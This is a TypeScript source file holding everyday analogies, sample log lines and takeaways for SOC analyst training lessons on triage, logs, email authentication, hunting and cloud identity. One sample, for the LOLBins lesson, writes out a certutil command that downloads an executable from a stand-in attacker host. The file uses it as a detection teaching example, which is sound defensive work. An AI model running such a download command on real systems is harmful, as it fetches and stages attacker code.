// Plain-English everyday analogies + concrete mini-examples for Academy lessons.
// Imported inside LessonStudio (lazy Academy chunk only — zero shell bundle cost).
// All log/packet/account snippets are synthetic training examples.
import type { TrackLesson } from './academy-types'

export interface QuickLessonExample {
  /** Simple everyday mental model a fresher grasps in 10 seconds. */
  analogy: string
  /** Concrete short real-shift snippet (command, log line, header, or scenario). */
  sample: string
  /** One-line plain takeaway explaining what to check first. */
  takeaway: string
  /** True when custom-authored; false when derived from the lesson's worked case. */
  curated: boolean
}

const CURATED_EXAMPLES: Record<string, Omit<QuickLessonExample, 'curated'>> = {
  // ---------------- SOC-101 (Foundations) ----------------
  'l1-01': {
    analogy: 'Think of a SOC like a hospital ER desk paired with security cameras: cameras record events, triage nurses check what is urgent first, and specialists handle surgery.',
    sample: 'Alert: "12 failed logins then 1 success" → L1 checks: was it a real user forgetting a password, or a stranger from another country?',
    takeaway: 'Never jump straight from an alarm name to panic — check who, what, where, and when first.',
  },
  'l1-02': {
    analogy: 'Like an emergency room: L1 is triage intake, L2 is the attending doctor running tests, and L3 is the specialist hunting hidden issues across the whole building.',
    sample: 'L1 sees suspicious PowerShell on one laptop → gathers parent process & user → hands a clean ticket to L2 to check if 50 other laptops ran it too.',
    takeaway: 'Good escalations hand off proven facts, not just a screenshot of the alert title.',
  },
  'l1-16': {
    analogy: 'CIA is a bank vault: Confidentiality = locked door, Integrity = tamper-evident seal, Availability = the bank actually stays open when customers arrive.',
    sample: 'Ransomware breaks all three at once: data stolen (C), files modified (I), and systems locked offline (A).',
    takeaway: 'Ask which letter(s) of CIA an alert threatens — that instantly tells you how urgent the business impact is.',
  },
  'l1-17': {
    analogy: 'Defenders have to guard every window and door of a house; an attacker only needs one unlocked window to climb inside.',
    sample: '10,000 patched laptops do not stop a single leaked VPN password without MFA.',
    takeaway: 'Prioritize the doors attackers actually walk through first (internet-facing apps, email, identity).',
  },
  'l1-03': {
    analogy: 'An IP address is the street address of a building; a port number is the apartment door (443 = HTTPS lobby, 22 = SSH maintenance door, 3389 = RDP remote desk).',
    sample: '10.20.14.18:54812 → 198.51.100.44:443  (high random port 54812 means your laptop started the call to web server port 443)',
    takeaway: 'The high ephemeral source port always reveals which side initiated the connection.',
  },
  'l1-04': {
    analogy: 'Normal traffic is rush-hour office commuters arriving at 9 AM; suspicious traffic is one delivery van visiting the back alley at 3 AM every 60 seconds.',
    sample: 'Normal: 200 different websites during workday. Suspicious: 1 tiny 1 KB packet to the same unknown IP every 60s overnight.',
    takeaway: 'Compare against the host’s own 30-day routine and its peer group before calling something abnormal.',
  },
  'l1-18': {
    analogy: 'Active Directory is the company building badge office — every login ticket (Kerberos) says who you are and which rooms your badge opens.',
    sample: 'Helpdesk laptop logs into a Domain Controller as "svc-backup" → unusual because service accounts should not sit at human desks.',
    takeaway: 'Check account type (human vs service vs admin) on every identity alert.',
  },
  'l1-05': {
    analogy: 'Windows Event Logs are a flight black box: 4624 logs who unlocked the cockpit, 4688 logs which program started, and 7045 logs a brand-new auto-start gadget.',
    sample: 'Event 4624 · LogonType 10 (RDP) → remote desktop login. LogonType 3 → network share/SMB. LogonType 9 → runas /netonly.',
    takeaway: 'One Event ID + LogonType pair answers 80% of "how did they get in?" questions.',
  },
  'l1-06': {
    analogy: 'Linux keeps a paper diary in /var/log/: auth.log tracks door knocks (SSH), cron schedules alarms, and auditd records exact keystrokes of system calls.',
    sample: 'stat /root/.bash_history → Size: 0 (freshly modified!) = warning sign someone wiped their diary.',
    takeaway: 'Empty history files do NOT mean "nothing happened" — always cross-check auth.log, auditd, and network logs.',
  },
  'l1-07': {
    analogy: 'Telemetry is like security camera coverage across a mall — if the camera in the parking garage lost power, zero footage does NOT mean nobody drove in.',
    sample: 'SIEM search returns 0 rows → check "Log health: last event received?" before concluding the host is clean.',
    takeaway: 'Always verify the log source was actually sending events during the alert window.',
  },
  'l1-08': {
    analogy: 'A SIEM is Google Search for every log in the company — instead of walking to 500 laptops, you ask one search box to pull the matching lines together.',
    sample: 'DeviceProcessEvents | where Timestamp > ago(24h) | where FileName =~ "powershell.exe"',
    takeaway: 'Start broad with time + entity, then narrow step-by-step so you never hide real evidence with over-tight filters.',
  },
  'l1-19': {
    analogy: 'Filtering logs is like panning for gold: shake out the mud (time window + known healthy noise) without throwing away the nuggets.',
    sample: 'Check ±15 minutes around the alert first — widen to 24h–7d only when hunting the root cause or repeat visits.',
    takeaway: 'A bad time zone (UTC vs local IST/EST) is the #1 beginner mistake that makes real logs look "missing".',
  },
  'l1-09': {
    analogy: 'Alert triage is a detective checklist: read the ticket, collect clues FOR and AGAINST, try to prove yourself wrong (benign check), then decide.',
    sample: 'Alert: PowerShell -enc → FOR: obfuscated command. AGAINST: parent is signed SCCM updater, matches change CHG-441.',
    takeaway: 'Always write down one benign explanation and test it before declaring a breach.',
  },
  'l1-10': {
    analogy: 'Enrichment is running a background check on a suspicious visitor’s ID card — who owns it, how old is it, and have other security teams flagged it?',
    sample: 'Domain registered 2 days ago + zero corporate history + 1st-time sender = high risk. Registered 12 years ago + CDN = check deeper.',
    takeaway: 'A clean VirusTotal score never proves a file is safe; attackers rotate fresh hashes constantly.',
  },
  'l1-12': {
    analogy: 'Checking email headers is like reading the postmark on an envelope — anyone can type "CEO" on the letter inside, but the postmark reveals which city actually mailed it.',
    sample: 'From: ceo@company.com | Return-Path: bounce@evil-mail.co | SPF: fail | DMARC: fail → forged envelope!',
    takeaway: 'Judge the headers and Reply-To before trusting the polite wording in the email body.',
  },
  'l1-20': {
    analogy: 'SPF checks the sender’s IP address list, DKIM checks the wax seal signature, and DMARC checks whether the seal’s domain matches the visible "From:" line.',
    sample: 'SPF=pass (otherdomain.net) + DKIM=none + From: billing@company.com → DMARC=FAIL because domains do NOT align.',
    takeaway: 'DMARC requires BOTH a pass (SPF or DKIM) AND alignment with the visible From: domain.',
  },
  'l1-21': {
    analogy: 'IDOR is changing the room number on a hotel key URL (/receipt?id=101 → /receipt?id=102) and finding the door still unlocks someone else’s room.',
    sample: 'GET /orders/1001..1040 → 39×403 then 1×200 by the same user = active enumeration that just found one open door.',
    takeaway: 'Watch sequences (many 403s followed by a 200), not just isolated web errors.',
  },
  'l1-13': {
    analogy: 'Incident response follows fire-drill order: spot the smoke (Detect), close the fire doors (Contain), put out the fire (Eradicate), rebuild safely (Recover).',
    sample: 'Stolen session cookie → revoke active tokens FIRST, then reset password, then check inbox rules.',
    takeaway: 'Contain fast enough to stop bleeding, without wiping the host before saving forensic clues.',
  },
  'l1-14': {
    analogy: 'A handover note is like a shift nurse writing patient vitals on a chart — the next nurse should know what happened, what is done, and what is still unknown.',
    sample: 'OBSERVED: 38 failed + 1 MFA-approved login. INFERRED: likely AiTM/fatigue. UNKNOWN: 02:00–03:30 session gap.',
    takeaway: 'Always separate facts (OBSERVED), guesses (INFERRED), and blind spots (UNKNOWN).',
  },
  'l1-22': {
    analogy: 'Malware families behave like burglars with habits: stealers quietly photocopy passwords, loaders unlock the door for friends, ransomware locks the furniture and leaves a ransom note.',
    sample: 'Office doc → cmd/powershell → drops unsigned .exe in %APPDATA% → Run key persistence → outbound HTTPS.',
    takeaway: 'Follow the behavior chain (parent → child → persistence → network) rather than memorizing malware names.',
  },
  'l1-23': {
    analogy: 'CVSS is how sharp a knife is; KEV/EPSS is whether a burglar is actively holding it outside your unlocked front door right now.',
    sample: 'CVSS 9.8 on an isolated offline lab box vs CVSS 7.5 in CISA KEV on your public VPN → patch the public VPN FIRST.',
    takeaway: 'Risk = Reachability + Active Exploitation + Asset Criticality — never raw CVSS alone.',
  },
  'l1-15': {
    analogy: 'The Cyber Kill Chain is the 7 steps of a bank heist: casing the building, making lockpicks, slipping past reception, picking the lock, staying inside, calling the getaway driver, taking the cash.',
    sample: 'Valid stolen password login skips Weaponization — real intrusions skip and loop stages.',
    takeaway: 'Breaking ANY early stage stops the heist before the attacker reaches Actions on Objectives.',
  },
  'l1u-02': {
    analogy: 'An infostealer steals the stamped museum wristband (session cookie) so the thief walks straight past the ticket booth without needing your password or MFA.',
    sample: 'User signs in from new ASN with NO password prompt — cookie replay! Revoking sessions kicks the thief out immediately.',
    takeaway: 'Resetting a password alone does NOT kill a stolen active session token — revoke tokens first.',
  },

  // ---------------- SOC-201 (Investigation & Response) ----------------
  'l2-01': {
    analogy: 'LOLBins are everyday kitchen knives used by a burglar — signed by Microsoft (certutil, mshta, rundll32), so antivirus often trusts them unless you check HOW they were run.',
    sample: 'certutil.exe -urlcache -split -f http://evil.example/a.exe C:\\Temp\\a.exe  → normal cert tool downloading an executable!',
    takeaway: 'Always join Sysmon Event 1 → 3/10 using unique ProcessGuid, never recycled numeric PIDs.',
  },
  'l2-07': {
    analogy: 'OAuth consent abuse is like handing a stranger a spare house key with "read all mail forever" printed on it — changing your front-door lock does NOT take that key back.',
    sample: 'Entra Audit: "Consent to application" with Mail.ReadWrite + offline_access from an unverified publisher.',
    takeaway: 'Revoke malicious OAuth grants and enterprise app service principals, not just the user password.',
  },
  'l2-03': {
    analogy: 'NetFlow is your phone bill (who called whom, for how long, how much data); PCAP is the full recorded voice call.',
    sample: 'DNS TXT query 180 chars long with random base64 labels → possible DNS tunneling hiding data inside lookups.',
    takeaway: 'Use NetFlow/Zeek to spot the needle in the haystack, then pull PCAP only for that exact conversation.',
  },
  'l2-24': {
    analogy: 'KQL (Microsoft) and SPL (Splunk) read the same story in two dialects: pick the table, filter early by time, group by user/host, and count outliers.',
    sample: 'SigninLogs | where TimeGenerated > ago(24h) | where ResultType != 0 | summarize Fails=count() by IPAddress',
    takeaway: 'Filter timestamp and high-selectivity fields first so hunts run fast and never hit query timeouts.',
  },
  'l2-18': {
    analogy: 'Business Email Compromise (BEC) is redirecting a real invoice payout by slipping a fake bank-account letter into an existing email thread.',
    sample: 'New Inbox Rule: "If subject contains invoice → move to RSS Feeds + mark read" right after a suspicious login.',
    takeaway: 'Check inbox forwarding/hidden rules AND verify wire-detail changes out-of-band by phone.',
  },
  'l2-19': {
    analogy: 'Ransomware response is like stopping a building fire before it reaches the backup generator room.',
    sample: 'First 30 min: isolate infected subnets, protect Domain Controllers + backup vaults, revoke admin tokens, preserve memory/logs.',
    takeaway: 'Never restore from backups until you have confirmed the attacker’s persistence and access path are evicted.',
  },
  'l2u-01': {
    analogy: 'MFA fatigue (push bombing) is ringing someone’s doorbell 15 times at 2 AM until they groggily press "Approve" just to make the noise stop.',
    sample: '6 denied MFA pushes + 1 approved push from an unmanaged device/unusual ASN = high-confidence takeover signal.',
    takeaway: 'Number-matching MFA and session revocation stop push bombing far better than password resets alone.',
  },

  // ---------------- SOC-301 (Hunting & Detection Engineering) ----------------
  'l3-01': {
    analogy: 'Alert triage waits for the smoke detector to beep; threat hunting walks through the house with a flashlight looking for footprints that never triggered an alarm.',
    sample: 'Hypothesis: "Attackers abuse scheduled tasks under %APPDATA%." → Falsifier: check healthy software deployers first.',
    takeaway: 'Every hunt ends in one of three honest verdicts: Confirmed, Refuted (with healthy logs), or Inconclusive (with logging gaps).',
  },
  'l3-06': {
    analogy: 'A detection rule is a smoke alarm: too sensitive and people rip out the batteries (alert fatigue); too loose and a real fire burns silently.',
    sample: '118/120 alerts from signed deploy-svc.exe → add narrow exclusion on (ParentImage + Signature), keep all other hits.',
    takeaway: 'Always measure precision, recall, and field availability across real benign traffic before shipping a rule.',
  },
  'l3-15': {
    analogy: 'A beacon is like a lighthouse flashing every 60 seconds; normal web browsing is random streetlights turning on and off.',
    sample: 'Interval: 300s, jitter: 1.3%, payload: ~400 bytes out → inspect owning process + destination domain age.',
    takeaway: 'Low jitter alone can still be an updater — combine interval regularity with signer, prevalence, and domain age.',
  },
  'l3-16': {
    analogy: 'Think of hunting queries as writing a question in two languages so you can move seamlessly between Sentinel (KQL) and Splunk (SPL).',
    sample: 'SPL: index=winevent EventCode=4625 | stats count by src_ip  ↔  KQL: SecurityEvent | where EventID==4625 | summarize count() by IpAddress',
    takeaway: 'Check table schema and empty-window log health before trusting any zero-row hunt result.',
  },

  // ---------------- NET-401 (Networking) ----------------
  'net-01': {
    analogy: 'Networking layers are nested mailing envelopes: the message (HTTP) goes inside a numbered envelope (TCP port 443), inside a city-addressed box (IP), inside a local courier bag (Ethernet MAC).',
    sample: 'Ethernet (MAC) → IPv4 (10.0.1.5→93.184.216.34) → TCP (52110→443) → TLS (SNI: example.com)',
    takeaway: 'MAC addresses change at every router hop; IP addresses stay the same end-to-end (unless NAT rewrites them).',
  },
  'net-16': {
    analogy: 'SASE/SSE moves the office firewall into the cloud so remote workers get the same security inspection whether they sit in HQ or a coffee shop.',
    sample: 'Remote laptop → cloud proxy (SSE) inspects TLS + blocks bad domains → SaaS app.',
    takeaway: 'When users leave the corporate VPN, expect DNS/proxy telemetry in the cloud SSE logs instead of HQ firewalls.',
  },

  // ---------------- CLOUD-401 (Cloud & Identity) ----------------
  'cloud-01': {
    analogy: 'In the cloud, identity IS the new firewall — an attacker rarely breaks a physical server; they borrow a leaked API key or session token.',
    sample: 'No perimeter breach needed: stolen AWS access key calls CreateUser + AttachUserPolicy from a home ISP.',
    takeaway: 'Correlate IdP sign-in logs (Entra/IAM) with control-plane audit logs (CloudTrail/Azure Activity).',
  },
  'cloud-09': {
    analogy: 'Conditional Access is the bouncer’s clipboard at a VIP club: "Even if you know the password, no managed laptop + weird country = no entry."',
    sample: 'Policy check: User = Finance, Risk = High, Device = Unmanaged → Block or require phishing-resistant FIDO2.',
    takeaway: 'Always inspect Conditional Access report-only vs enforced mode — report-only logs risk without blocking it.',
  },

  // ---------------- DET-401 (Detection Engineering) ----------------
  'det-bridge-01': {
    analogy: 'Good detections watch for behaviors (trying 40 locked doors in 2 minutes) instead of static stickers (a single file hash that changes in 1 second).',
    sample: 'Rule idea: catch any unsigned binary spawning cmd/powershell from %TEMP% rather than blocking one MD5 hash.',
    takeaway: 'Move up the Pyramid of Pain: hashes break daily; behavior rules survive attacker retooling.',
  },

  // ---------------- CTI-401 (Threat Intelligence) ----------------
  'cti-01': {
    analogy: 'Threat intel is weather forecasting, not just counting yesterday’s raindrops — answer a real decision-maker’s question (PIR) before collecting feeds.',
    sample: 'Bad intel: "Here are 5,000 random IPs." Good intel: "3 domains used by our sector’s top phishing kit this week."',
    takeaway: 'Every IOC needs freshness, source reliability (Admiralty code), and a check for shared CDN infrastructure.',
  },
}

/**
 * Returns a plain-English quick example for ANY of the 214 lessons:
 * curated analogy/snippet when authored, otherwise derived honestly from the
 * lesson's real worked scenario and first baseline/evidence artifact.
 */
export function quickExampleForLesson(lesson: TrackLesson): QuickLessonExample | null {
  const hit = CURATED_EXAMPLES[lesson.id]
  if (hit) return { ...hit, curated: true }

  const scenario = lesson.worked?.scenario?.trim()
  const firstEv = lesson.evidence?.[0]
  const firstLine = firstEv?.content?.split('\n').find((x) => x.trim())?.trim()
  const firstTip = lesson.tips?.[0]?.trim()
  if (!scenario && !firstLine) return null

  return {
    analogy: scenario
      ? scenario.length > 210 ? `${scenario.slice(0, 207).trimEnd()}…` : scenario
      : `Real-shift context for "${lesson.title}".`,
    sample: firstLine
      ? (firstLine.length > 180 ? `${firstLine.slice(0, 177).trimEnd()}…` : firstLine)
      : (lesson.worked?.steps?.[0]?.action ?? 'Walk through the investigation steps below.'),
    takeaway: firstTip
      ? (firstTip.length > 180 ? `${firstTip.slice(0, 177).trimEnd()}…` : firstTip)
      : (firstEv?.proves ?? 'Correlate multiple independent signals before reaching a verdict.'),
    curated: false,
  }
}
